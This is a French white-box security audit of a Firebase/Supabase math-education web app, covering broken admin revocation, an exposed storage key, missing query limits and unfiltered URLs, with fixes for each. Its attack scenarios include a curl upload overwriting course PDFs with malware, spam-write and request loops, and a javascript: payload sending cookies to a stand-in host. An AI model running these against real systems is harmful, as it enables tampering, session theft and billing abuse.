# Audit de sécurité white-box — MathMaroc (`math-abadi`)

**Date :** 3 août 2026
**Périmètre :** React 19 / Vite 6 / TypeScript, Firebase (Auth + Firestore + Storage), Supabase Storage, déploiement Vercel. Aucune Cloud Function, aucun backend intermédiaire.
**Méthode :** revue exhaustive du code source (`src/`, `firestore.rules`, `storage.rules`, `vite.config.ts`, `package.json`, `.env.example`, `firebase.json`, `vercel.json`, `.npmrc`).

---

## Synthèse exécutive

L'application repose sur un modèle **BaaS sans backend** : 100 % des opérations CRUD partent du navigateur via le SDK client Firestore. Conséquence architecturale majeure : **`firestore.rules` et `storage.rules` constituent l'unique frontière de sécurité réelle**. Tout contrôle présent dans `AuthContext.tsx` ou `ProtectedRoute.tsx` est purement cosmétique et contournable en trois lignes dans la console du navigateur.

Les règles Firestore existantes sont d'un niveau supérieur à la moyenne pour ce type de projet : l'auto-élévation de privilèges naïve (un utilisateur qui écrit `role: 'admin'` sur son propre document) **est correctement bloquée**. C'est le point positif principal.

En revanche, l'audit identifie **2 failles critiques**, **3 élevées**, **4 moyennes** et **4 faibles**. La plus grave n'est pas une faille d'élévation mais une **faille de révocation** : aucun des deux mécanismes de retrait des droits administrateur exposés dans l'interface ne révoque réellement l'accès.

| Sévérité | Nombre | Titres |
|---|---|---|
| 🔴 CRITIQUE | 2 | Révocation des droits admin inopérante · Clé Supabase anon exposée sans contrôle d'accès |
| 🟠 ÉLEVÉE | 3 | Base Firestore `(default)` sans règles · Absence de `limit()` (DoS / coût) · Absence de validation de schéma dans les règles |
| 🟡 MOYENNE | 4 | Injection de la clé Gemini dans le bundle · Fuite d'informations techniques · URI `javascript:` non filtrées · Lecture Firestore parasite à chaque page |
| 🔵 FAIBLE | 4 | Absence d'en-têtes de sécurité HTTP · Sensibilité à la casse des emails · Absence de journal d'audit · Métadonnées de build résiduelles |

---

# 🔴 CRITIQUE

## C-01 — Révocation des droits administrateur inopérante (Broken Access Control, OWASP A01)

**Sévérité :** CRITIQUE
**Localisation :**
- `src/admin/context/AuthContext.tsx` lignes 176-192, 211-219, 230-238
- `src/lib/firestore.ts` lignes 720-757 (`updateUserRole`, `revokeAdminEmail`)
- `src/admin/pages/Users/UserList.tsx` lignes 51-94, 133-151
- `firestore.rules` ligne 115

### Description du risque

Le système d'autorisation admin possède **deux sources de vérité indépendantes** :
1. `users/{uid}.role == 'admin'` — évaluée par `hasFirestoreAdminRole()` dans les règles
2. `adminAuthorizations/{email}.isActive == true` — évaluée par `hasAdminAuthorization()`

L'interface `/admin/users` expose deux actions de révocation distinctes, et **aucune des deux ne révoque effectivement l'accès**, car chacune ne traite qu'une seule des deux sources.

### Scénario d'attaque n°1 — Ré-élévation automatique après rétrogradation

1. Bob est administrateur. Son email figure dans `adminAuthorizations` (`isActive: true`) et son document `users/{bobUid}` porte `role: 'admin'`.
2. Alice, administratrice, clique sur **« Retirer admin »** dans `/admin/users`. L'appel `userService.updateUserRole(bobUid, 'user')` (`firestore.ts:720`) écrit `role: 'user'`. L'interface affiche « Le rôle administrateur a été retiré. » Alice considère l'incident clos.
3. **L'entrée `adminAuthorizations/bob@…` n'a pas été touchée.**
4. Bob se déconnecte puis se reconnecte. Dans `resolveUserRole()` (`AuthContext.tsx:176`), la branche suivante s'exécute :

```ts
if (await hasEmailAdminAuthorization(normalizedEmail)) {
  await syncUserProfile(user, { …, role: 'admin', … });
  return 'admin';                       // ← ré-élévation silencieuse
}
```

5. Les règles Firestore **autorisent explicitement** cette réécriture (`firestore.rules:115`) :

```
(request.resource.data.role == 'admin' && hasAdminAuthorization())
```

6. **Bob est de nouveau administrateur, sans aucune action d'Alice, et sans trace visible.**

### Scénario d'attaque n°2 — Révocation d'email sans effet

Symétriquement, si Alice clique sur **« Retirer »** dans la liste des emails autorisés, `revokeAdminEmail()` (`firestore.ts:749`) supprime `adminAuthorizations/bob@…` mais **laisse `users/{bobUid}.role === 'admin'`**. `hasFirestoreAdminRole()` continue de renvoyer `true` : Bob reste administrateur **définitivement**, y compris côté règles Firestore.

**Impact :** un administrateur licencié, un compte compromis ou un prestataire dont la mission est terminée conserve un accès complet en écriture sur l'ensemble du contenu du site. L'opérateur croit légitimement avoir révoqué l'accès — c'est ce qui rend la faille critique plutôt qu'élevée.

### Correctif

Le correctif structurel consiste à **supprimer la double source de vérité**. `adminAuthorizations` devient la source unique ; `users/{uid}.role` devient un champ purement décoratif (affichage), jamais consulté pour autoriser quoi que ce soit.

**1. Règles Firestore** — voir le fichier complet en annexe A. Extrait clé :

```
// AVANT (deux sources, révocation partielle possible)
function hasTrustedAdminAccess() {
  return isAuthenticated() && (hasAdminClaim() || hasFirestoreAdminRole() || allowAuthenticatedAdminTestAccess());
}
function hasOperationalAdminAccess() {
  return hasTrustedAdminAccess() || hasAdminAuthorization();
}

// APRÈS (source unique : claim personnalisé OU autorisation email active)
function isAdmin() {
  return isSignedIn() && hasVerifiedEmail() && (
    request.auth.token.admin == true ||
    request.auth.token.role == 'admin' ||
    (
      exists(/databases/$(database)/documents/adminAuthorizations/$(emailKey())) &&
      get(/databases/$(database)/documents/adminAuthorizations/$(emailKey())).data.isActive == true
    )
  );
}
```

Avec cette règle, supprimer (ou passer `isActive: false` sur) le document `adminAuthorizations/{email}` **révoque l'accès instantanément et intégralement**, y compris pour une session déjà ouverte, dès la requête suivante.

**2. `src/admin/context/AuthContext.tsx`** — remplacer intégralement `resolveUserRole` :

```ts
async function resolveUserRole(user: User): Promise<'admin' | 'user'> {
  const normalizedEmail = normalizeEmailAddress(user.email);

  // 1) Custom claim (source la plus forte, posée par le SDK Admin si un backend est ajouté un jour)
  try {
    const tokenResult = await user.getIdTokenResult();
    if (hasAdminClaim(tokenResult.claims as Record<string, unknown>)) {
      void touchUserProfile(user, 'admin').catch(console.error);
      return 'admin';
    }
  } catch (error) {
    console.error('Error reading auth claims:', error);
  }

  // 2) Source de vérité unique : adminAuthorizations/{email}
  let isAuthorizedAdmin = false;
  try {
    isAuthorizedAdmin = await hasEmailAdminAuthorization(normalizedEmail);
  } catch (error) {
    console.error('Error reading admin authorization:', error);
    return 'user'; // fail-closed : en cas d'erreur, jamais admin
  }

  const role: 'admin' | 'user' = isAuthorizedAdmin ? 'admin' : 'user';

  // 3) users/{uid} est un miroir d'affichage, jamais une source d'autorisation.
  try {
    await touchUserProfile(user, role);
  } catch (error) {
    console.error('Error syncing user profile:', error);
  }

  return role;
}
```

> Les fonctions `getLegacyDefaultDocumentSnapshot`, `ensureUserProfile` et l'import de `defaultDb` deviennent inutiles et doivent être supprimés (voir aussi É-01).

**3. `src/lib/firestore.ts`** — rendre les deux actions de l'interface cohérentes :

```ts
async updateUserRole(id: string, role: UserRole, email?: string) {
  try {
    // Miroir d'affichage
    await setDoc(doc(db, 'users', id), { uid: id, role, updatedAt: Timestamp.now() }, { merge: true });

    // Source de vérité : sans cette étape, la rétrogradation est annulée à la reconnexion
    const normalizedEmail = email ? normalizeEmailAddress(email) : '';
    if (normalizedEmail) {
      if (role === 'admin') {
        await setDoc(
          doc(db, 'adminAuthorizations', normalizedEmail),
          { email: normalizedEmail, isActive: true, updatedAt: Timestamp.now() },
          { merge: true }
        );
      } else {
        await deleteDoc(doc(db, 'adminAuthorizations', normalizedEmail));
      }
    }
  } catch (error) {
    handleFirestoreError(error, OperationType.WRITE, `users/${id}`);
  }
},

async revokeAdminEmail(email: string, uid?: string) {
  const normalizedEmail = normalizeEmailAddress(email);
  try {
    await deleteDoc(doc(db, 'adminAuthorizations', normalizedEmail));
    // Nettoyage du miroir, pour éviter un badge « Administrateur » fantôme dans l'UI
    if (uid) {
      await setDoc(doc(db, 'users', uid), { role: 'user', updatedAt: Timestamp.now() }, { merge: true });
    }
  } catch (error) {
    handleFirestoreError(error, OperationType.DELETE, `adminAuthorizations/${normalizedEmail}`);
  }
},
```

**4. `src/admin/pages/Users/UserList.tsx` ligne 71** — transmettre l'email :

```ts
await userService.updateUserRole(targetUser.id, nextRole, targetUser.email ?? undefined);
```

Et ligne 142, transmettre l'uid correspondant :

```ts
const linkedUser = users.find((item) => item.email?.toLowerCase() === email);
await userService.revokeAdminEmail(email, linkedUser?.id);
```

---

## C-02 — Clé Supabase exposée dans le bundle avec opérations d'écriture non authentifiées

**Sévérité :** CRITIQUE (conditionnée à la configuration RLS du bucket, à vérifier immédiatement)
**Localisation :** `src/lib/supabase.ts` lignes 42-98 ; `src/lib/firestore.ts` lignes 760-848

### Description du risque

Les opérations de stockage de fichiers passent par l'API REST Supabase Storage, appelées **directement depuis le navigateur** :

```ts
const response = await fetch(`${supabaseEnv.url}/storage/v1/object/${supabaseEnv.bucket}/${encodedPath}`, {
  method: 'POST',
  headers: {
    apikey: supabaseEnv.publishableKey,
    Authorization: `Bearer ${supabaseEnv.publishableKey}`,  // ← clé anon, PAS un JWT utilisateur
    'x-upsert': 'true',                                     // ← autorise l'écrasement de fichiers existants
    'Content-Type': file.type || 'application/octet-stream', // ← MIME contrôlé par le client
  },
  body: file,
});
```

Trois problèmes cumulés :

1. **Aucune identité utilisateur n'est transmise.** Le code n'utilise pas `@supabase/supabase-js` ni Supabase Auth. La requête arrive chez Supabase avec le rôle `anon`. Supabase **ne peut structurellement pas savoir** si l'appelant est administrateur : le token Firebase de l'utilisateur n'est jamais envoyé.
2. **`VITE_SUPABASE_PUBLISHABLE_KEY` est intégrée au bundle JavaScript public** (préfixe `VITE_` = injection à la compilation). N'importe qui peut l'extraire en ouvrant les DevTools et rejouer ces requêtes hors de l'application.
3. **`x-upsert: true`** permet l'écrasement, et le `Content-Type` provient de `file.type`, c'est-à-dire du client.

La seule barrière restante est la politique **RLS du bucket Supabase**, qui ne figure pas dans ce dépôt et n'a donc pas pu être auditée.

### Scénario d'attaque

Si le bucket autorise les opérations `INSERT` / `UPDATE` / `DELETE` au rôle `anon` (configuration fréquente lorsqu'un bucket est créé en « public » sans restreindre l'écriture) :

```bash
# Clé extraite du bundle JS public en 10 secondes
curl -X POST "https://<projet>.supabase.co/storage/v1/object/admin-files/courses/cours-sm-1.pdf" \
  -H "apikey: <clé_anon_publique>" \
  -H "Authorization: Bearer <clé_anon_publique>" \
  -H "x-upsert: true" \
  -H "Content-Type: application/pdf" \
  --data-binary @malware.pdf
```

Conséquences : **remplacement des supports de cours par du contenu malveillant distribué depuis une URL de confiance** (les élèves téléchargent en confiance), **défacement**, **suppression massive** de tous les fichiers pédagogiques, ou **hébergement de contenu illicite** sur le quota du projet. En envoyant `Content-Type: text/html`, l'attaquant obtient en prime une page HTML arbitraire servie depuis le domaine Supabase (support de phishing crédible).

> **Note d'exactitude :** l'interface d'administration actuelle ne propose plus de champ d'upload (les formulaires utilisent des URL externes saisies à la main) ; `storageService.uploadFile` est donc du code mort côté UI. **Cela ne réduit en rien le risque** : l'attaquant appelle l'API Supabase directement, l'absence de bouton dans l'interface n'est pas un contrôle de sécurité. En revanche `storageService.deleteFile` est bien vivant (appelé par `deleteCourse`, `deleteResource`, `deleteExercise`, `deleteExam`).

### Correctif

**Étape 1 — Vérification immédiate (5 minutes, à faire maintenant).**
Dashboard Supabase → *Storage* → bucket `admin-files` (valeur de `VITE_SUPABASE_STORAGE_BUCKET`) → *Policies*. Vérifier qu'**aucune policy n'accorde `INSERT`, `UPDATE` ou `DELETE` au rôle `anon`**. Seul `SELECT` peut légitimement rester public.

Politique de lecture seule minimale à appliquer :

```sql
-- Lecture publique autorisée (les fichiers de cours doivent être téléchargeables)
create policy "public_read_admin_files"
on storage.objects for select
to anon, authenticated
using ( bucket_id = 'admin-files' );

-- Aucune policy anon en écriture : INSERT/UPDATE/DELETE restent refusés par défaut (RLS deny-by-default)
```

**Étape 2 — Correctif structurel recommandé.** Deux options, par ordre de préférence :

*Option A (recommandée) — abandonner Supabase et utiliser Firebase Storage.* `storage.rules` est déjà écrit, déjà déployé, et vérifie réellement l'identité de l'appelant via le token Firebase. Le double stockage n'apporte aucune valeur ici et double la surface d'attaque. Concrètement : supprimer `src/lib/supabase.ts`, retirer les branches `hasSupabaseStorageConfig` de `storageService` (`firestore.ts:760-848`), et supprimer les variables `VITE_SUPABASE_*`.

*Option B — conserver Supabase, mais passer par une fonction serverless.* Créer `api/upload.ts` sur Vercel qui (1) vérifie le token Firebase via `firebase-admin`, (2) confirme le rôle admin, (3) effectue l'upload avec la clé `service_role` Supabase — **jamais exposée au navigateur**, stockée en variable d'environnement serveur sans préfixe `VITE_`.

**Étape 3 — durcissement de l'upload** (si l'upload est réactivé un jour) :

```ts
const ALLOWED_MIME = new Set(['application/pdf', 'image/png', 'image/jpeg', 'image/webp']);
const MAX_UPLOAD_BYTES = 20 * 1024 * 1024; // 20 Mo

export function assertUploadIsAllowed(file: File) {
  if (!ALLOWED_MIME.has(file.type)) {
    throw new Error(`Type de fichier non autorisé : ${file.type || 'inconnu'}`);
  }
  if (file.size > MAX_UPLOAD_BYTES) {
    throw new Error(`Fichier trop volumineux (max ${MAX_UPLOAD_BYTES / 1024 / 1024} Mo).`);
  }
}
```

> À noter : cette validation côté client reste purement ergonomique. La contrainte réelle doit être posée dans les policies RLS Supabase ou dans `storage.rules` (`request.resource.size`, `request.resource.contentType`).

---

# 🟠 ÉLEVÉE

## É-01 — La base Firestore `(default)` est lue par l'application mais aucune règle n'y est déployée

**Sévérité :** ÉLEVÉE
**Localisation :** `firebase.json` lignes 2-7 ; `src/lib/firebase.ts` lignes 58-62 ; `src/admin/context/AuthContext.tsx` lignes 51-62, 74-75, 154, 205 ; `firestore.rules` lignes 21-22, 32-33

### Description du risque

`firebase.json` ne déploie `firestore.rules` **que sur la base nommée** :

```json
"firestore": [ { "database": "ai-studio-e0739e51-9a37-4f5e-bdda-f858a3b0087c", "rules": "firestore.rules" } ]
```

Or l'application initialise **deux** instances Firestore (`firebase.ts:58-62`) et lit activement la base `(default)` via `getLegacyDefaultDocumentSnapshot()` pour y chercher des documents `users/{uid}` et `adminAuthorizations/{email}` (fallback « legacy »).

Deux conséquences :

1. **Aucune règle n'est déployée sur la base `(default)`.** Si cette base existe et a été créée en *mode test* (règles par défaut `allow read, write: if request.time < …` puis, après expiration, refus — mais en mode « open » sur certains parcours de création : `allow read, write: if true`), elle est **ouverte en lecture et en écriture à Internet**. Un attaquant peut y écrire `users/{sonUid}` avec `role: 'admin'` ; `resolveUserRole()` lira ce document (`AuthContext.tsx:154, 205`) et **accordera le rôle admin dans l'interface**. L'accès en écriture sur la base nommée resterait refusé, mais l'attaquant obtient la lecture de l'ensemble des brouillons, de la liste des utilisateurs et des emails administrateurs — soit une fuite de données personnelles (RGPD).
2. **Les appels `get()` inter-bases dans `firestore.rules` (lignes 21-22 et 32-33) sont inopérants.** Les fonctions `get()` / `exists()` des règles Firestore ne peuvent accéder qu'à la base sur laquelle la règle s'exécute. Le chemin codé en dur `/databases/(default)/documents/...` ne pointe pas vers une autre base : `(default)` y est interprété littéralement et ne correspond à rien. Ces branches ne renvoient jamais `true` — elles donnent une fausse impression de couverture.

### Correctif

**1. Supprimer complètement le mécanisme de fallback « legacy ».** Il n'apporte rien et crée une seconde surface d'attaque non protégée.

`src/lib/firebase.ts` :

```ts
// SUPPRIMER
export const defaultDb = getFirestore(app, DEFAULT_FIRESTORE_DATABASE_ID);

// REMPLACER PAR une instance unique
export const db = getFirestore(app, resolvedFirestoreDatabaseId);
```

`src/admin/context/AuthContext.tsx` : supprimer `getLegacyDefaultDocumentSnapshot` et tous ses appels (déjà couvert par le correctif C-01, qui réécrit `resolveUserRole`).

**2. Purger les branches mortes des règles** (lignes 20-23 et 31-34 de `firestore.rules`) — voir annexe A.

**3. Vérifier l'état de la base `(default)` dans la console Firebase.** Si elle existe et n'est pas utilisée : la supprimer, ou lui déployer des règles de refus total :

```
rules_version = '2';
service cloud.firestore {
  match /databases/{database}/documents {
    match /{document=**} { allow read, write: if false; }
  }
}
```

Puis l'ajouter à `firebase.json` pour que ce verrou soit versionné et redéployé :

```json
{
  "firestore": [
    { "database": "ai-studio-e0739e51-9a37-4f5e-bdda-f858a3b0087c", "rules": "firestore.rules" },
    { "database": "(default)", "rules": "firestore.default-deny.rules" }
  ],
  "storage": { "rules": "storage.rules" }
}
```

---

## É-02 — Aucune requête Firestore n'est limitée : épuisement de quota et explosion de facturation

**Sévérité :** ÉLEVÉE
**Localisation :** `src/lib/firestore.ts` lignes 74-87 (`listCollection`, aucun `limit()`), 383-425, 466-496, 560-589, 615-644, 711-718 ; `src/pages/Home.tsx` lignes 39-45

### Description du risque

`listCollection()` n'applique **jamais** de `limit()` — le module n'importe même pas `limit` depuis `firebase/firestore`. Toute lecture ramène l'intégralité de la collection.

Le cas le plus coûteux est la page d'accueil, accessible sans authentification (`Home.tsx:39-45`) :

```ts
const [cycleData, levelData, courseData, exerciseData, resourceData] = await Promise.all([
  cycleService.getCycles(),
  levelService.getLevels(),
  courseService.getCourses(),       // ← TOUS les cours publiés
  exerciseService.getExercises(),   // ← TOUS les exercices
  resourceService.getResources(),   // ← TOUTES les ressources
]);
```

Ces trois collections complètes sont téléchargées **à chaque affichage de la page d'accueil**, alors que le seul usage réel est (a) trois compteurs affichés dans la bande de statistiques et (b) les trois cours les plus populaires (`.slice(0, 3)`).

### Scénario d'attaque

Firestore facture **par document lu**. Avec 500 cours, 800 exercices et 400 ressources, chaque chargement de la page d'accueil consomme ~1 700 lectures. Une simple boucle non authentifiée :

```bash
while true; do curl -s https://www.abdellahabadi.com/ > /dev/null; done
```

…ne suffit pas seule (le HTML est statique), mais le même effet est trivialement obtenu en rejouant les requêtes REST Firestore, ou plus simplement en ouvrant la page dans un onglet avec un rafraîchissement automatique. À 1 700 lectures par chargement et 10 chargements par seconde, on dépasse **le quota gratuit de 50 000 lectures/jour en moins de 5 secondes**, puis la facturation démarre. Coût potentiel : plusieurs centaines d'euros par jour, et indisponibilité du site pour les élèves une fois le quota atteint.

C'est le cas typique de l'A05:2021 (Security Misconfiguration) doublé d'un déni de service économique.

### Correctif

**1. Ajouter une limite systématique dans `listCollection` (`src/lib/firestore.ts`) :**

```ts
import { /* … */ limit, orderBy } from 'firebase/firestore';

const DEFAULT_QUERY_LIMIT = 100;
const MAX_QUERY_LIMIT = 500;

async function listCollection<T extends { id: string }>(
  collectionName: string,
  sorter?: (a: T, b: T) => number,
  constraints: QueryConstraint[] = [],
  maxResults: number = DEFAULT_QUERY_LIMIT
) {
  try {
    const effectiveLimit = Math.min(Math.max(1, maxResults), MAX_QUERY_LIMIT);
    const collectionRef = collection(db, collectionName);
    const snapshot = await getDocs(query(collectionRef, ...constraints, limit(effectiveLimit)));
    const items = snapshot.docs.map((item) => toEntity<T>(item.id, item.data() as Record<string, unknown>));
    return sorter ? items.sort(sorter) : items;
  } catch (error) {
    handleFirestoreError(error, OperationType.LIST, collectionName);
  }
}
```

**2. Remplacer les compteurs de la page d'accueil par une agrégation serveur.** `getCountFromServer` est facturé **1 lecture par requête** au lieu de N :

```ts
import { collection, getCountFromServer, query, where } from 'firebase/firestore';
import { db } from '../lib/firebase';

export async function getPublishedCounts() {
  const published = (name: string) =>
    getCountFromServer(query(collection(db, name), where('status', '==', 'published')));

  const [courses, exercises, resources] = await Promise.all([
    published('courses'),
    published('exercises'),
    published('resources'),
  ]);

  return {
    courses: courses.data().count,
    exercises: exercises.data().count,
    resources: resources.data().count,
  };
}
```

Dans `Home.tsx`, remplacer les trois appels `get*()` complets par `getPublishedCounts()` + un `courseService.getCourses({ limit: 3 })` pour la section « Cours populaires ». Gain : de ~1 700 lectures à **~6 lectures** par affichage.

**3. Faire respecter la limite côté serveur** (règles Firestore — c'est le seul contrôle qu'un attaquant ne peut pas contourner) :

```
allow list: if isAdmin() || (request.query.limit <= 100 && resource.data.status == 'published');
```

> ⚠️ **Ordre de déploiement impératif :** cette règle exige que **toutes** les requêtes de liste du client passent explicitement un `limit()`. Déployez d'abord le correctif applicatif (point 1), vérifiez le site en production, **puis seulement** la règle. L'ordre inverse casse toutes les pages publiques.

---

## É-03 — Aucune validation de schéma dans les règles Firestore

**Sévérité :** ÉLEVÉE
**Localisation :** `firestore.rules` lignes 54-118 (toutes les collections)

### Description du risque

Chaque collection se contente de `allow write: if hasOperationalAdminAccess();`. Aucune règle ne contrôle :
- les **champs autorisés** (`hasOnly()`) — n'importe quel champ arbitraire peut être injecté ;
- les **types** — `status` pourrait valoir `42`, `order` une chaîne de 1 Mo ;
- les **valeurs admises** — `status` n'est pas restreint à `['draft', 'published']` ;
- la **taille** des documents — un champ `content` peut approcher la limite de 1 Mio par document.

`saveCollectionDocument()` (`firestore.ts:102-132`) transmet `...data` tel quel, sans filtrage : la forme réelle du document est intégralement dictée par le client.

### Scénario d'attaque

Un compte administrateur compromis (phishing sur un compte Google, session volée, ou tout simplement le scénario C-01 où un ex-administrateur conserve son accès) peut, sans passer par l'interface :

```js
// Console du navigateur, session admin
for (let i = 0; i < 5000; i++) {
  await setDoc(doc(db, 'courses', `spam-${i}`), {
    status: 'published',
    title: 'A'.repeat(50000),
    content: 'X'.repeat(900000),   // ~900 Ko par document
    payloadArbitraire: { … }        // champ inexistant dans le schéma
  });
}
```

Résultat : ~4,5 Go injectés, saturation du quota de stockage, explosion des coûts, et corruption du modèle de données (les champs inattendus se propagent dans l'interface publique). C'est aussi le vecteur d'escalade naturel après C-01.

### Correctif

Ajouter des validateurs par collection. Extrait pour `courses` (le fichier complet est en annexe A) :

```
function isValidStatus(value) {
  return value in ['draft', 'published'];
}

function isReasonableString(value, maxLength) {
  return value is string && value.size() <= maxLength;
}

function isValidCourse() {
  let d = request.resource.data;
  return d.keys().hasOnly([
      'id', 'title', 'description', 'content', 'cycleId', 'levelId', 'chapterId',
      'filiereId', 'filiereIds', 'status', 'difficulty', 'duration', 'youtubeUrl',
      'pdfUrl', 'pdfPath', 'coverImageUrl', 'coverImagePath', 'objectives', 'tags',
      'authorId', 'authorName', 'createdAt', 'updatedAt'
    ])
    && isReasonableString(d.title, 300)
    && isReasonableString(d.description, 2000)
    && isReasonableString(d.content, 200000)
    && isValidStatus(d.status)
    && d.cycleId is string && d.levelId is string
    && d.objectives is list && d.objectives.size() <= 50
    && d.tags is list && d.tags.size() <= 30;
}

match /courses/{courseId} {
  allow get:    if resource.data.status == 'published' || isAdmin();
  allow list:   if isAdmin() || resource.data.status == 'published';
  allow create, update: if isAdmin() && isValidCourse();
  allow delete: if isAdmin();
}
```

---

# 🟡 MOYENNE

## M-01 — Injection de `GEMINI_API_KEY` dans le bundle client

**Sévérité :** MOYENNE (latente — pas de fuite effective à ce jour)
**Localisation :** `vite.config.ts` lignes 34-36

```ts
define: {
  'process.env.GEMINI_API_KEY': JSON.stringify(env.GEMINI_API_KEY),
},
```

### Description du risque

`define` effectue une substitution textuelle **à la compilation**. Toute occurrence de `process.env.GEMINI_API_KEY` dans le code source est remplacée par la valeur littérale de la clé, qui se retrouve alors **en clair dans un fichier JavaScript public**.

**Vérification effectuée :** un `grep` sur `src/` ne trouve aucune occurrence de `process.env` ni de `GEMINI`. **Aucune clé ne fuit aujourd'hui.** Il s'agit donc d'une bombe à retardement, héritée du gabarit Google AI Studio : le jour où un développeur (ou un assistant IA) écrit `process.env.GEMINI_API_KEY` pour ajouter une fonctionnalité, la clé part en production sans le moindre avertissement. Une clé Gemini exposée est immédiatement moissonnée par les robots qui scannent les bundles JS publics, avec facturation à la charge du propriétaire du projet.

### Correctif

Supprimer purement et simplement le bloc `define` de `vite.config.ts` :

```ts
export default defineConfig(() => {
  return {
    plugins: [react(), tailwindcss()],
    resolve: { alias: { '@': path.resolve(__dirname, '.') } },
    server: { hmr: process.env.DISABLE_HMR !== 'true' },
    build: { rollupOptions: { output: { manualChunks: getManualChunk } } },
  };
});
```

L'import `loadEnv` et la variable `env` deviennent inutilisés — les retirer également. Retirer aussi `GEMINI_API_KEY` et `APP_URL` de `.env.example`, qui sont des résidus du gabarit AI Studio sans rapport avec cette application. Si un appel à Gemini devient nécessaire un jour, il devra impérativement passer par une fonction serverless côté Vercel.

---

## M-02 — Fuite d'informations techniques dans les messages d'erreur affichés

**Sévérité :** MOYENNE
**Localisation :** `src/lib/firestore.ts` lignes 59-68 ; `src/admin/lib/utils.ts` lignes 186-211 ; `src/admin/pages/Login.tsx` lignes 29-34, 108-121

### Description du risque

`handleFirestoreError` sérialise le message d'erreur Firebase brut accompagné du chemin de collection, et le propage jusqu'à l'interface :

```ts
console.error('Firestore Error:', JSON.stringify(errInfo));
throw new Error(JSON.stringify(errInfo));
```

`parseFirebaseErrorMessage` (`utils.ts:191`) reconstruit ensuite un message affiché à l'écran contenant le nom du projet Firebase, l'identifiant de la base active, et les chemins exacts du modèle d'autorisation :

> « Permissions insuffisantes dans Firebase. Vérifie le rôle admin dans `users/{uid}` ou l'autorisation dans `adminAuthorizations/{email}`, confirme `VITE_FIREBASE_DATABASE_ID` (base active : `ai-studio-e0739e51-…`)… »

Pire, la page de connexion (`Login.tsx:108-121`) affiche **sans authentification préalable réussie**, à tout visiteur qui atteint l'écran « accès refusé » : son UID, le chemin de document attendu, l'identifiant du projet Firebase et l'identifiant de la base Firestore.

### Scénario d'attaque

Un attaquant se connecte avec un compte Google quelconque sur `/admin/login`. L'écran d'accès refusé lui livre gratuitement la cartographie complète du backend : nom du projet, nom de la base, structure exacte du modèle d'autorisation (`users/{uid}.role`, `adminAuthorizations/{email}.isActive`). Ce sont précisément les informations nécessaires pour cibler les tentatives d'écriture décrites en C-01 et É-01, sans avoir à deviner quoi que ce soit.

### Correctif

Distinguer les messages destinés aux développeurs (console) de ceux destinés aux utilisateurs (écran) :

```ts
// src/lib/firestore.ts
function handleFirestoreError(error: unknown, operationType: OperationType, path: string | null): never {
  // Détail complet réservé à la console (utile en développement)
  console.error('Firestore Error:', { operationType, path, error });

  // Message générique pour l'interface, sans détail d'infrastructure
  const publicMessages: Record<OperationType, string> = {
    [OperationType.LIST]:   "Impossible de charger ces données pour le moment.",
    [OperationType.GET]:    "Impossible de charger cet élément pour le moment.",
    [OperationType.WRITE]:  "L'enregistrement a échoué. Vérifiez vos droits puis réessayez.",
    [OperationType.DELETE]: "La suppression a échoué. Vérifiez vos droits puis réessayez.",
    [OperationType.UPLOAD]: "L'envoi du fichier a échoué.",
  };

  throw new Error(publicMessages[operationType]);
}
```

Dans `Login.tsx`, remplacer le bloc de diagnostic (lignes 108-121) par un message neutre — « Ce compte n'est pas autorisé à accéder à l'administration. Contactez un administrateur. » — et conserver le détail dans un `console.debug` uniquement actif si `import.meta.env.DEV`.

---

## M-03 — Absence de validation du schéma d'URL (`javascript:` dans un `href`)

**Sévérité :** MOYENNE
**Localisation :** `src/admin/lib/utils.ts` lignes 106-134 (`normalizeExternalFileUrl`, `normalizeExternalImageUrl`) ; rendu dans `src/pages/CoursePage.tsx` lignes 192, 247, 283, 294, 364, 373 ; `src/components/Layout.tsx` ligne 378

### Description du risque

Les fonctions de normalisation renvoient la chaîne saisie **telle quelle** dès lors qu'elle ne correspond pas à un lien Google Drive :

```ts
export function normalizeExternalFileUrl(value: string) {
  const trimmedValue = value.trim();
  if (!trimmedValue) return '';
  const googleDriveFileId = getGoogleDriveFileId(trimmedValue);
  if (googleDriveFileId) return `https://drive.google.com/uc?export=download&id=${googleDriveFileId}`;
  return trimmedValue;   // ← aucune vérification de schéma
}
```

Ces valeurs alimentent directement des attributs `href` (`CoursePage.tsx:247` : `href={resource.fileUrl || resource.externalUrl}`) et `src`. Une valeur `javascript:fetch('https://evil.tld?c='+document.cookie)` est rendue par React avec un simple avertissement en console — elle **n'est pas bloquée** — et s'exécute au clic de la victime, dans l'origine de l'application.

L'exploitation requiert un compte administrateur (ou l'exploitation préalable de C-01 / É-01), ce qui limite la sévérité à MOYENNE. Il s'agit néanmoins d'un XSS stocké permettant de transformer un accès administrateur en compromission des sessions des visiteurs.

### Correctif

```ts
const SAFE_URL_SCHEMES = ['http:', 'https:', 'mailto:'];

export function sanitizeExternalUrl(value: string): string {
  const trimmed = value.trim();
  if (!trimmed) return '';

  // Les chemins relatifs internes restent autorisés
  if (trimmed.startsWith('/')) return trimmed;

  try {
    const parsed = new URL(trimmed);
    return SAFE_URL_SCHEMES.includes(parsed.protocol) ? parsed.toString() : '';
  } catch {
    return ''; // chaîne non parsable → rejetée
  }
}
```

Puis appliquer `sanitizeExternalUrl` en sortie de `normalizeExternalFileUrl` et `normalizeExternalImageUrl`, ainsi qu'au rendu de `settings.youtubeUrl`, `instagramUrl`, `facebookUrl`, `twitterUrl` dans `Layout.tsx:119-127`. Compléter par la restriction de schéma dans les règles Firestore (annexe A) :

```
d.externalUrl == '' || d.externalUrl.matches('^https?://.*')
```

> **Point positif confirmé :** aucun usage de `dangerouslySetInnerHTML`, ni du plugin `rehype-raw`, n'a été trouvé dans le projet. Le rendu Markdown/LaTeX (`CoursePage.tsx:313-318`, `react-markdown` + `remark-math` + `rehype-katex`) échappe le HTML par défaut. **Aucun XSS stocké n'est possible via le contenu des cours** — c'est un choix d'implémentation correct qu'il faut préserver : n'ajoutez jamais `rehype-raw` à cette chaîne.

---

## M-04 — Lecture Firestore parasite systématiquement refusée à chaque chargement de page

**Sévérité :** MOYENNE (fiabilité / coût / bruit d'observabilité)
**Localisation :** `src/lib/firebase.ts` lignes 65-79

```ts
async function testConnection() {
  try {
    await getDocFromServer(doc(db, '_internal_', 'connection_test'));
    console.log('Firestore connection verified');
  } catch (error) { /* … */ }
}
testConnection();   // ← exécuté à l'import du module, donc à chaque chargement de page
```

### Description du risque

